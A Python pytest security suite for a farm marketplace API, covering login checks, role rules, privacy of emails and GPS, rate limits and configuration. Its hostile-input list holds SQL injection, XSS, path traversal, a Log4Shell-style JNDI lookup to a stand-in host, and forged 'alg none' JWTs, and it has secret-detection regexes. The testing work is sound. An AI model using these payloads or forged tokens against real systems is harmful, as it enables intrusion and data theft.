"""Phase 7: authorization, privacy, input safety, rate limits and configuration.

These tests are built from the live OpenAPI description, so a new endpoint is checked
automatically and a forgotten login check makes a test fail.
"""

import base64
import json
import os
import re
import subprocess
import sys
from datetime import UTC, datetime, timedelta
from pathlib import Path

import jwt
import pytest

from app import middleware, security, throttle
from app.main import app
from tests.conftest import PASSWORD, demand_body, harvest_body
from tests.test_marketplace import buyer, create, farmer, other_farmer, photo, png, put_loc, upload_dir  # noqa: F401

ROOT = Path(__file__).resolve().parent.parent

# The ONLY endpoints that may be used without logging in.
PUBLIC = {
    ("post", "/auth/forgot"),  # always answers the same, whether or not the email exists
    ("post", "/auth/login"),
    ("post", "/auth/reset"),  # needs the emailed one-time secret
    ("post", "/auth/register"),
    ("get", "/catalog"),  # categories and units for forms
    ("get", "/health"),
    ("get", "/locations/areas"),  # province and district names
    ("get", "/public/listings"),  # the public marketplace: a short fixed set of fields, rate limited
    ("get", "/public/listings/{listing_id}"),
}


def operations():
    for path, item in app.openapi()["paths"].items():
        for method, op in item.items():
            yield method, path, op


PROTECTED = sorted((m, p) for m, p, op in operations() if "security" in op)


@pytest.fixture()
def other_buyer(make_actor):
    return make_actor("b2@x.zm", "buyer", "Green Grocer", buyer_type="trader")


# --- who may use what ---------------------------------------------------------------------


def test_the_public_endpoints_are_exactly_the_allowed_ones():
    found = {(m, p) for m, p, op in operations() if "security" not in op}
    assert found == PUBLIC, f"Unexpected public endpoints: {found ^ PUBLIC}"


@pytest.mark.parametrize("method,path", PROTECTED)
def test_protected_endpoints_refuse_missing_and_wrong_credentials(client, method, path):
    url = re.sub(r"\{[^}]+\}", "1", path)
    for headers in ({}, {"Authorization": "Bearer garbage"}, {"Authorization": "Basic YTpi"}, {"Authorization": "Bearer "}):
        r = client.request(method, url, headers=headers)
        assert r.status_code == 401, f"{method} {url} with {headers} -> {r.status_code}"


def _token(payload, key=None, alg="HS256"):
    return jwt.encode(payload, key or security.SECRET_KEY, algorithm=alg)


def _forged_none(sub):
    enc = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()  # noqa: E731
    return f"{enc({'alg': 'none', 'typ': 'JWT'})}.{enc({'sub': str(sub), 'exp': 4102444800})}."


def test_forged_expired_and_odd_tokens_are_refused(client, farmer):
    future = datetime.now(UTC) + timedelta(hours=1)
    past = datetime.now(UTC) - timedelta(minutes=1)
    bad = {
        "signed with someone else's key": _token({"sub": str(farmer.id), "exp": future}, key="k" * 40),
        "alg none": _forged_none(farmer.id),
        "expired": _token({"sub": str(farmer.id), "exp": past}),
        "no expiry": jwt.encode({"sub": str(farmer.id)}, security.SECRET_KEY, algorithm="HS256"),
        "unknown user": _token({"sub": "99999", "exp": future}),
        "non numeric subject": _token({"sub": "abc", "exp": future}),
        "no subject": _token({"exp": future}),
        "other algorithm": _token({"sub": str(farmer.id), "exp": future}, alg="HS512"),
    }
    for name, tok in bad.items():
        r = client.get("/auth/me", headers={"Authorization": f"Bearer {tok}"})
        assert r.status_code == 401, name


def test_a_token_cannot_be_edited_to_become_someone_else(client, farmer, buyer):
    head, payload, sig = farmer.headers["Authorization"].split()[1].split(".")
    body = json.loads(base64.urlsafe_b64decode(payload + "=="))
    body["sub"] = str(buyer.id)
    edited = base64.urlsafe_b64encode(json.dumps(body).encode()).rstrip(b"=").decode()
    r = client.get("/auth/me", headers={"Authorization": f"Bearer {head}.{edited}.{sig}"})
    assert r.status_code == 401
    assert client.get("/auth/me", headers=farmer.headers).json()["role"] == "farmer"


def test_tokens_expire(farmer):
    exp = jwt.decode(farmer.headers["Authorization"].split()[1], security.SECRET_KEY, algorithms=["HS256"])["exp"]
    assert datetime.fromtimestamp(exp, UTC) - datetime.now(UTC) <= timedelta(hours=8, minutes=1)


# Role rules. Each of these must answer 403 to the wrong role, before touching any data.
FARMER_ONLY = [
    ("get", "/harvests", None),
    ("post", "/harvests", harvest_body()),
    ("get", "/harvests/1", None),
    ("put", "/harvests/1", {"quantity_kg": 5}),
    ("delete", "/harvests/1", None),
    ("delete", "/harvests/1/images/1", None),
    ("get", "/harvests/1/status", None),
    ("get", "/dashboard", None),
    ("post", "/offers", {"harvest_id": 1, "demand_id": 1, "quantity_kg": 5}),
    ("post", "/enquiries/1/respond", {"action": "accept"}),
    ("post", "/enquiries/1/complete", None),
]
BUYER_ONLY = [
    ("post", "/demands", demand_body()),
    ("get", "/demands/mine", None),
    ("post", "/demands/1/close", None),
    ("get", "/farmers/nearby", None),
    ("post", "/enquiries", {"listing_id": 1, "quantity": 5}),
    ("post", "/enquiries/seen", None),
]


@pytest.mark.parametrize("method,path,body", FARMER_ONLY)
def test_buyers_cannot_use_farmer_endpoints(buyer, method, path, body):
    r = buyer.client.request(method, path, headers=buyer.headers, json=body)
    assert r.status_code == 403, f"{method} {path} -> {r.status_code}"


@pytest.mark.parametrize("method,path,body", BUYER_ONLY)
def test_farmers_cannot_use_buyer_endpoints(farmer, method, path, body):
    r = farmer.client.request(method, path, headers=farmer.headers, json=body)
    assert r.status_code == 403, f"{method} {path} -> {r.status_code}"


def test_buyers_cannot_upload_listing_photos(buyer, farmer):
    h = create(farmer)
    assert photo(buyer, h["id"]).status_code == 403


# --- other people's things ---------------------------------------------------------------------------


def test_nobody_can_reach_another_farmers_listing(farmer, other_farmer):
    h = create(farmer)
    hid = h["id"]
    c = other_farmer.client
    for method, path, body in [
        ("get", f"/harvests/{hid}", None),
        ("put", f"/harvests/{hid}", {"description": "mine now"}),
        ("delete", f"/harvests/{hid}", None),
        ("get", f"/harvests/{hid}/status", None),
    ]:
        assert c.request(method, path, headers=other_farmer.headers, json=body).status_code == 404, path
    assert photo(other_farmer, hid).status_code == 404
    assert farmer.get(f"/harvests/{hid}").json()["description"] == ""


def test_nobody_can_touch_other_peoples_offers_or_demands(farmer, other_farmer, buyer, other_buyer):
    h = create(farmer, kg=500)
    d = buyer.post("/demands", json=demand_body("tomatoes", 400)).json()
    offer = farmer.post("/offers", json={"harvest_id": h["id"], "demand_id": d["id"], "quantity_kg": 100}).json()
    # a farmer cannot offer from someone else's harvest
    r = other_farmer.post("/offers", json={"harvest_id": h["id"], "demand_id": d["id"], "quantity_kg": 10})
    assert r.status_code in (403, 404)
    # strangers cannot answer or cancel it
    for who in (other_buyer, other_farmer):
        for action in ("respond", "cancel"):
            r = who.client.post(f"/offers/{offer['id']}/{action}", headers=who.headers, json={"accept": True, "action": "accept"})
            assert r.status_code in (403, 404), (who, action, r.status_code)
    assert other_buyer.client.post(f"/demands/{d['id']}/close", headers=other_buyer.headers).status_code == 404
    assert other_buyer.get("/offers").json() == [] and other_farmer.get("/offers").json() == []
    assert buyer.get("/demands/mine").json()[0]["is_open"] is True
    assert buyer.get("/offers").json()[0]["status"] == "pending"


def test_profile_updates_cannot_change_identity_or_trust(client, farmer):
    before = client.get("/auth/me", headers=farmer.headers).json()
    r = farmer.client.put(
        "/profiles/me",
        headers=farmer.headers,
        json={"description": "hi", "role": "buyer", "email": "evil@x.zm", "verification_status": "verified", "id": 999, "buyer_type": "trader"},
    )
    assert r.status_code in (200, 422)
    after = client.get("/auth/me", headers=farmer.headers).json()
    assert (after["id"], after["email"], after["role"], after["buyer_type"]) == (before["id"], before["email"], before["role"], before["buyer_type"])
    assert client.get(f"/profiles/{farmer.id}", headers=farmer.headers).json()["verification_status"] == "unverified"


def test_registration_ignores_attempts_to_pick_trust_or_id(client):
    client.post("/auth/register", json={"accept_terms": True, "email": "first@x.zm", "password": PASSWORD, "name": "First", "role": "buyer", "buyer_type": "trader", "location": "Kafue"})
    r = client.post(
        "/auth/register",
        json={"accept_terms": True, "email": "new@x.zm", "password": PASSWORD, "name": "New", "role": "farmer", "location": "Kafue", "id": 1, "verification_status": "verified", "is_admin": True},
    )
    assert r.status_code == 201 and r.json()["id"] != 1
    login = client.post("/auth/login", data={"username": "new@x.zm", "password": PASSWORD}).json()
    h = {"Authorization": f"Bearer {login['access_token']}"}
    assert client.get(f"/profiles/{r.json()['id']}", headers=h).json()["verification_status"] == "unverified"


def test_listing_edits_cannot_change_the_owner_or_hidden_fields(farmer, other_farmer):
    h = create(farmer)
    r = farmer.client.put(f"/harvests/{h['id']}", headers=farmer.headers, json={"description": "ok", "farmer_id": other_farmer.id, "id": 999, "currency": "USD", "created_at": "2000-01-01T00:00:00"})
    assert r.status_code in (200, 422)
    assert [x["id"] for x in farmer.get("/harvests").json()] == [h["id"]]
    assert other_farmer.get("/harvests").json() == []
    again = farmer.get(f"/harvests/{h['id']}").json()
    assert again["currency"] == "ZMW" and again["created_at"] == h["created_at"]


# --- privacy sweep ----------------------------------------------------------------------------------------

FORBIDDEN_KEYS = {"email", "phone", "telephone", "mobile", "latitude", "longitude", "lat", "lon", "lng", "hashed_password", "password", "access_token"}
OWN_ONLY = {"/auth/me", "/locations/me", "/profiles/me"}  # a person's own details, shown only to them
REFERENCE = {"/locations/areas", "/catalog"}  # public geography (district centres), not anyone's position


def _keys(node):
    if isinstance(node, dict):
        for k, v in node.items():
            yield k
            yield from _keys(v)
    elif isinstance(node, list):
        for v in node:
            yield from _keys(v)


@pytest.fixture()
def world(make_actor, client):
    """Two farmers and two buyers, all with exact GPS, plus a listing, photo, demand, offer and enquiry."""
    people = {}
    spec = [
        ("farmer", "f1", "secret.farmer1@x.zm", "farmer", None, ("Lusaka", "Chongwe", -15.33017, 28.68013)),
        ("farmer2", "f2", "secret.farmer2@x.zm", "farmer", None, ("Copperbelt", "Kitwe", -12.80239, 28.21367)),
        ("buyer", "b1", "secret.buyer1@x.zm", "buyer", "retailer", ("Lusaka", "Lusaka", -15.41671, 28.28317)),
        ("buyer2", "b2", "secret.buyer2@x.zm", "buyer", "trader", ("Southern", "Choma", -16.80941, 26.98429)),
    ]
    for key, name, email, role, btype, (prov, dist, lat, lon) in spec:
        a = make_actor(email, role, name.upper(), buyer_type=btype)
        put_loc(a, prov, dist, latitude=lat, longitude=lon)
        a.client.put("/profiles/me", headers=a.headers, json={"description": f"About {name}"})
        a.secrets = {email, str(lat), str(lon), f"{lat:.3f}", f"{lon:.3f}"}  # public district centres have 2 decimals, so these cannot clash
        people[key] = a
    h = create(people["farmer"], kg=500)
    photo(people["farmer"], h["id"])
    people["farmer"].client.post("/profiles/me/picture", headers=people["farmer"].headers, files={"file": ("a.png", png(), "image/png")})
    d = people["buyer"].post("/demands", json=demand_body("tomatoes", 400)).json()
    people["farmer"].post("/offers", json={"harvest_id": h["id"], "demand_id": d["id"], "quantity_kg": 100})
    e = people["buyer"].post("/enquiries", json={"listing_id": h["id"], "quantity": 20, "message": "hello"}).json()
    people["listing"], people["enquiry"] = h, e
    return people


def _read_everything(viewer, w):
    """Every readable endpoint, with the ids that exist in the world."""
    urls = ["/dashboard", "/harvests", "/demands", "/demands/mine", "/offers", "/enquiries", "/enquiries/count", "/marketplace/listings",
            "/marketplace/listings?q=tomato&sort=nearest", "/marketplace/listings?radius_km=5000", "/farmers/nearby", "/farmers/nearby?crop=tomatoes&radius_km=500",
            "/catalog", "/locations/areas", "/auth/me", "/locations/me", "/profiles/me",
            f"/marketplace/listings/{w['listing']['id']}", f"/harvests/{w['listing']['id']}", f"/harvests/{w['listing']['id']}/status",
            f"/enquiries/{w['enquiry']['id']}"]
    urls += [f"/profiles/{w[k].id}" for k in ("farmer", "farmer2", "buyer", "buyer2")]
    for url in urls:
        r = viewer.client.get(url, headers=viewer.headers)
        assert r.status_code < 500, (url, r.status_code)
        if r.status_code == 200:
            yield url, r.text, r.json()


@pytest.mark.parametrize("who", ["farmer", "farmer2", "buyer", "buyer2"])
def test_nobody_ever_sees_anyone_elses_email_or_exact_position(world, who):
    viewer = world[who]
    others = set().union(*(world[k].secrets for k in ("farmer", "farmer2", "buyer", "buyer2") if k != who))
    seen = 0
    for url, text, data in _read_everything(viewer, world):
        seen += 1
        for secret in others:
            assert secret not in text, f"{who} saw {secret} at {url}"
        assert "$argon2" not in text and "hashed_password" not in text, url
        if url.split("?")[0] not in OWN_ONLY | REFERENCE:
            assert not (set(_keys(data)) & FORBIDDEN_KEYS), f"{who} got private keys at {url}: {set(_keys(data)) & FORBIDDEN_KEYS}"
    assert seen >= 12  # the sweep really did read things


def test_distances_are_rounded_to_five_kilometres_everywhere(world):
    buyer = world["buyer"]
    values = []
    for _, _, data in _read_everything(buyer, world):
        stack = [data]
        while stack:
            n = stack.pop()
            if isinstance(n, dict):
                values += [v for k, v in n.items() if k == "distance_km" and v is not None]
                stack += list(n.values())
            elif isinstance(n, list):
                stack += n
    assert values, "no distances were returned"
    assert all(v % 5 == 0 for v in values), values


def test_unauthenticated_visitors_only_get_non_personal_reference_data(client, world):
    for url in ("/catalog", "/locations/areas", "/health"):
        text = client.get(url).text
        for p in world.values():
            for s in getattr(p, "secrets", ()):
                assert s not in text


def test_a_fresh_install_has_no_invented_people_or_listings(client):
    """No seeded demo farmers or produce: everything on screen comes from real sign-ups."""
    from app.database import get_db
    from app.models import DemandListing, HarvestPlan, User

    db = next(app.dependency_overrides[get_db]())
    assert db.query(User).count() == db.query(HarvestPlan).count() == db.query(DemandListing).count() == 0


# --- hostile input never causes a crash or leaks ----------------------------------------------------------------

NASTY = [
    "'; DROP TABLE users;--",
    "' OR '1'='1",
    "<script>alert(1)</script>",
    '"><img src=x onerror=alert(1)>',
    "\x00null\x00",
    "a" * 10000,
    "🌽" * 200,
    "%", "_", "\\", "%_\\",
    "../../etc/passwd",
    "{{7*7}} ${7*7}",
    "${jndi:ldap://evil/a}",
    "‮evil‬",
    "  \t\n ",
    "1e999", "NaN", "-0",
]


def test_hostile_text_never_crashes_the_api(world, client):
    from urllib.parse import quote

    f, b = world["farmer"], world["buyer"]
    for text in NASTY:
        path_text = quote(text, safe="")
        calls = [
            client.post("/auth/login", data={"username": text, "password": text}),
            client.post("/auth/register", json={"accept_terms": True, "email": "x@x.zm", "password": text, "name": text, "role": "farmer", "location": text}),
            f.post("/harvests", json={**harvest_body(), "crop": text, "description": text, "quality": text, "location": text}),
            f.client.put("/profiles/me", headers=f.headers, json={"name": text, "description": text}),
            f.client.put("/locations/me", headers=f.headers, json={"province": text, "district": text, "town": text}),
            b.post("/demands", json={**demand_body(), "crop": text, "location": text}),
            b.post("/enquiries", json={"listing_id": world["listing"]["id"], "quantity": 1, "message": text}),
            b.get("/marketplace/listings", params={"q": text, "category": text, "farm_province": text, "farm_district": text, "sort": text}),
            b.get("/marketplace/listings", params={"q": text}),
            b.get("/farmers/nearby", params={"crop": text, "province": text, "district": text}),
            b.get(f"/profiles/{path_text}"),
            b.get(f"/media/produce/{path_text}"),
            client.get(f"/media/profiles/{path_text}"),
        ]
        for r in calls:
            assert r.status_code < 500, (text[:30], r.request.method, r.request.url.path, r.status_code, r.text[:200])
            assert r.headers.get("content-type", "").split(";")[0] in ("application/json", "text/plain", "image/jpeg"), r.headers.get("content-type")


def test_markup_is_stored_as_plain_text_and_returned_as_json(world):
    f, b = world["farmer"], world["buyer"]
    xss = "<script>alert(1)</script>"
    r = f.client.put("/profiles/me", headers=f.headers, json={"description": xss})
    assert r.status_code == 200
    p = b.client.get(f"/profiles/{f.id}", headers=b.headers)
    assert p.headers["content-type"].startswith("application/json")
    assert p.json()["description"] == xss  # kept as typed; React shows it as text, never as HTML


def test_search_wildcards_match_literally(world):
    b = world["buyer"]
    for q in ("%", "_", "t_m", "%mat"):
        assert b.get("/marketplace/listings", params={"q": q}).json()["total"] == 0, q


# --- sign-in and sign-up limits ----------------------------------------------------------------------------------------


def login(client, email, password):
    return client.post("/auth/login", data={"username": email, "password": password})


def test_repeated_wrong_passwords_lock_that_account_for_a_while(client, farmer, monkeypatch):
    clock = [1000.0]
    monkeypatch.setattr(throttle, "_clock", lambda: clock[0])
    for _ in range(throttle.LOGIN_PER_ACCOUNT):
        assert login(client, "f@x.zm", "wrong-password").status_code == 401
    r = login(client, "f@x.zm", PASSWORD)  # even the right password is refused while locked
    assert r.status_code == 429 and int(r.headers["retry-after"]) > 0
    assert "wait" in r.json()["detail"].lower()
    clock[0] += throttle.LOGIN_WINDOW + 5
    assert login(client, "f@x.zm", PASSWORD).status_code == 200


def test_one_locked_account_does_not_block_other_people(client, farmer, buyer):
    for _ in range(throttle.LOGIN_PER_ACCOUNT):
        login(client, "f@x.zm", "wrong-password")
    assert login(client, "f@x.zm", PASSWORD).status_code == 429
    assert login(client, "b@x.zm", PASSWORD).status_code == 200


def test_a_good_sign_in_resets_the_count(client, farmer):
    for _ in range(throttle.LOGIN_PER_ACCOUNT - 1):
        login(client, "f@x.zm", "wrong-password")
    assert login(client, "f@x.zm", PASSWORD).status_code == 200
    for _ in range(throttle.LOGIN_PER_ACCOUNT - 1):
        assert login(client, "f@x.zm", "wrong-password").status_code == 401


def test_guessing_many_accounts_from_one_place_is_stopped(client, monkeypatch):
    monkeypatch.setattr(throttle, "LOGIN_PER_VISITOR", 6)
    for i in range(6):
        assert login(client, f"nobody{i}@x.zm", "whatever-123").status_code == 401  # unknown emails count too
    assert login(client, "someone.new@x.zm", "whatever-123").status_code == 429


def test_sign_ups_are_limited_per_connection(client, monkeypatch):
    monkeypatch.setattr(throttle, "REGISTER_PER_VISITOR", 3)
    body = lambda i: {"accept_terms": True, "email": f"u{i}@x.zm", "password": PASSWORD, "name": "U", "role": "farmer", "location": "Kafue"}  # noqa: E731
    assert [client.post("/auth/register", json=body(i)).status_code for i in range(3)] == [201, 201, 201]
    r = client.post("/auth/register", json=body(4))
    assert r.status_code == 429 and "retry-after" in r.headers


@pytest.mark.parametrize("password", ["password", "12345678", "aaaaaaaa", "Farmlink", "zambia123", "mary.phiri", "mary.phiri@x.zm"])
def test_obvious_passwords_are_refused(client, password):
    r = client.post("/auth/register", json={"accept_terms": True, "email": "mary.phiri@x.zm", "password": password, "name": "Mary", "role": "farmer", "location": "Kafue"})
    assert r.status_code == 422, password


def test_a_normal_password_is_accepted(client):
    r = client.post("/auth/register", json={"accept_terms": True, "email": "mary@x.zm", "password": "mango-tree-42", "name": "Mary", "role": "farmer", "location": "Kafue"})
    assert r.status_code == 201


# --- headers and size limits -------------------------------------------------------------------------------------------------


@pytest.mark.parametrize("url,status", [("/health", 200), ("/auth/me", 401), ("/nope", 404), ("/media/produce/" + "a" * 32 + ".jpg", 404)])
def test_security_headers_are_on_every_response(client, url, status):
    r = client.get(url)
    assert r.status_code == status
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["x-frame-options"] == "DENY"
    assert r.headers["referrer-policy"] == "no-referrer"
    assert "camera=()" in r.headers["permissions-policy"]


def test_headers_are_not_repeated_when_a_route_sets_its_own(client, farmer):
    h = create(farmer)
    url = photo(farmer, h["id"]).json()["images"][0]["url"]
    r = client.get(url)
    assert r.status_code == 200 and r.headers["x-content-type-options"] == "nosniff"  # one value, not "nosniff, nosniff"


def test_oversized_json_is_refused_up_front(client):
    r = client.post("/auth/login", content=b"x" * (middleware.JSON_BODY_LIMIT + 1), headers={"content-type": "application/x-www-form-urlencoded"})
    assert r.status_code == 413 and "too large" in r.json()["detail"]
    assert r.headers["x-content-type-options"] == "nosniff"


def test_oversized_body_is_stopped_even_without_a_content_length(client):
    """A client can leave out or fake Content-Length. The limit counts the bytes actually sent."""
    def chunks():
        for _ in range(40):
            yield b"y" * 16384

    r = client.post("/auth/login", content=chunks(), headers={"content-type": "application/x-www-form-urlencoded"})
    assert r.status_code == 413


def test_upload_limit_is_larger_but_still_enforced(client, farmer):
    h = create(farmer)
    big = b"z" * (middleware.UPLOAD_BODY_LIMIT + 1024)
    r = farmer.client.post(f"/harvests/{h['id']}/images", headers=farmer.headers, files={"file": ("a.png", big, "image/png")})
    assert r.status_code == 413
    r = farmer.client.post("/profiles/me/picture", headers=farmer.headers, files={"file": ("a.png", big, "image/png")})
    assert r.status_code == 413
    assert photo(farmer, h["id"]).status_code == 201  # a normal photo still works


# --- production configuration ----------------------------------------------------------------------------------------------------


def test_production_refuses_a_missing_or_weak_secret():
    with pytest.raises(RuntimeError, match="not set"):
        security.load_secret(None, production=True)
    with pytest.raises(RuntimeError, match="at least"):
        security.load_secret("short", production=True)
    assert security.load_secret("k" * 40, production=True) == "k" * 40


def test_development_gets_a_random_key_each_time():
    a, b = security.load_secret(None, production=False), security.load_secret(None, production=False)
    assert a != b and len(a) >= 32


def _run_app(env):
    code = "from app.main import app; print(app.docs_url, app.redoc_url, app.openapi_url)"
    full = {**{k: v for k, v in os.environ.items() if not k.startswith("FARMLINK_")}, "DATABASE_URL": "sqlite://", **env}
    return subprocess.run([sys.executable, "-c", code], cwd=ROOT, env=full, capture_output=True, text=True)


def test_production_start_up_needs_a_key_and_hides_the_api_docs():
    assert _run_app({"FARMLINK_ENV": "production"}).returncode != 0
    ok = _run_app({"FARMLINK_ENV": "production", "FARMLINK_SECRET_KEY": "p" * 48})
    assert ok.returncode == 0, ok.stderr
    assert ok.stdout.split()[-3:] == ["None", "None", "None"]
    dev = _run_app({})
    assert dev.returncode == 0 and "/docs" in dev.stdout


# --- time, secrets and front end hygiene -------------------------------------------------------------------------------------------


def test_every_timestamp_in_the_api_says_it_is_utc(world):
    stamps = []
    for _, _, data in _read_everything(world["buyer"], world):
        stack = [data]
        while stack:
            n = stack.pop()
            if isinstance(n, dict):
                stamps += [v for k, v in n.items() if k.endswith("_at") and v]
                stamps += [v for k, v in n.items() if k == "member_since" and v]
                stack += list(n.values())
            elif isinstance(n, list):
                stack += n
    assert stamps
    assert all(re.search(r"(Z|[+-]00:?00)$", s) for s in stamps), [s for s in stamps if not re.search(r"(Z|[+-]00:?00)$", s)][:3]


SKIP = {"node_modules", "dist", ".venv", "venv", "__pycache__", ".pytest_cache", ".git", "uploads"}


def _files(base, suffixes):
    for p in base.rglob("*"):
        if p.is_file() and p.suffix in suffixes and not (set(p.relative_to(base).parts) & SKIP):
            yield p


def test_no_secret_files_or_hardcoded_keys_in_the_project():
    ignored = (ROOT / ".gitignore").read_text()
    for needed in (".env", "*.db", "uploads/", "node_modules/"):
        assert needed in ignored, f".gitignore should list {needed}"
    env_files = [p for p in ROOT.rglob(".env*") if not (set(p.relative_to(ROOT).parts) & SKIP) and p.name != ".env.example"]
    assert env_files == []
    patterns = [r"BEGIN (RSA |EC )?PRIVATE KEY", r"FARMLINK_SECRET_KEY\s*=\s*[\"'](?!\$\()[^\"']{6,}", r"AKIA[0-9A-Z]{16}", r"sk-[A-Za-z0-9]{20,}", r"password\s*=\s*[\"'][^\"']{6,}[\"']"]
    hits = []
    for p in [*_files(ROOT / "app", {".py"}), *_files(ROOT / "frontend" / "src", {".js", ".jsx"}), *_files(ROOT / "migrations", {".py"}), ROOT / "README.md"]:
        text = p.read_text(errors="ignore")
        hits += [f"{p.name}: {pat}" for pat in patterns if re.search(pat, text)]
    assert hits == []


def test_front_end_never_writes_raw_html_or_runs_text_as_code():
    risky = [r"dangerouslySetInnerHTML", r"\.innerHTML\s*=", r"\beval\(", r"new Function\(", r"document\.write", r"insertAdjacentHTML"]
    bad = []
    for p in _files(ROOT / "frontend" / "src", {".js", ".jsx"}):
        text = p.read_text()
        bad += [f"{p.name}: {r}" for r in risky if re.search(r, text) and not p.name.endswith(".test.js")]
        for m in re.finditer(r"<a\b[^>]*target=\"_blank\"[^>]*>", text):
            if "noopener" not in m.group(0):
                bad.append(f"{p.name}: target=_blank without rel=noopener")
    assert bad == []
